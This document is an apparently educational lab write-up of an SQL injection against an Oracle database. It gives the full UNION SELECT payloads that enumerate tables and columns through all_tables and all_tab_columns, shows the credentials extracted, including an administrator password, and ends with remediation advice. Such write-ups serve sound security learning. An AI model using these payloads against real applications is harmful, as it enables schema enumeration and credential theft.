# SQL injection attack, listing the database contents on Oracle

**OWASP 2025 category:** A05 Injection
**Tools:** Burp Suite (Repeater)

## Goal
Discover the database schema (table and column names) on an Oracle database, then extract credentials from the discovered table.

## Vulnerable endpoint
```
GET /filter?category=<value>
```

## Steps
1. Confirmed the column count and text compatibility: `Gifts' UNION SELECT 'WER','jlj' FROM dual--` succeeded with 2 text columns (Oracle's required `FROM dual` syntax).
2. Queried Oracle's built-in `all_tables` system view to list every table name accessible to the current database user:
   ```
   Gifts' UNION SELECT table_name,NULL FROM all_tables--
   ```
   This returned many built-in Oracle system tables (`DR$*` and similar) alongside an application-specific table with a randomized name: `USERS_WRUYTO`.
3. Queried `all_tab_columns`, filtered to the discovered table, to find its column names:
   ```
   Gifts' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name = 'USERS_WRUYTO'--
   ```
   This revealed two relevant columns: `USERNAME_ZXUCOP` and `PASSWORD_HAZEMQ`.
4. Used the discovered table and column names to directly extract the credential data:
   ```
   Gifts' UNION SELECT USERNAME_ZXUCOP,PASSWORD_HAZEMQ FROM USERS_WRUYTO--
   ```

## Payload
```
GET /filter?category=Gifts' UNION SELECT USERNAME_ZXUCOP,PASSWORD_HAZEMQ FROM USERS_WRUYTO--
```

## Result
The response listed every user's credentials, including:
```
administrator  h55yfisueneqhqbqi5s5
carlos          5gvwvjsqawn0mayv44ar
wiener          kri2apfpzqbtfrqa5wf6
```
Confirming the lab was solved.

## Why it works
Oracle provides built-in system views, `all_tables` and `all_tab_columns`, listing every table and column accessible to the current database user, functionally equivalent to `information_schema` on MySQL/PostgreSQL/MSSQL. Since the injection point permits arbitrary `UNION SELECT` statements, these views can be queried directly to enumerate the entire database schema, table names first, then column names for a specific table, before finally querying the discovered table and columns to extract the real data.

## Impact
An attacker needs no prior knowledge of the application's database structure to achieve full data extraction on Oracle, just as on other database engines; the built-in metadata views let them discover and exploit any table, including ones with randomized names intended to resist guessing.

## Remediation
- Use parameterized queries so that injected SQL (including queries against `all_tables`/`all_tab_columns`) is never possible.
- Restrict the database account used by the application from having unnecessary visibility into schema metadata.

## Takeaways
- Oracle's schema enumeration uses its own system views (`all_tables`, `all_tab_columns`) rather than the standard `information_schema` used by other engines; recognizing which to use depends on having already fingerprinted the database type.
- The same 4-step enumeration pattern (confirm columns → list tables → list columns of target table → extract data) applies across all database engines, only the specific system view names differ.
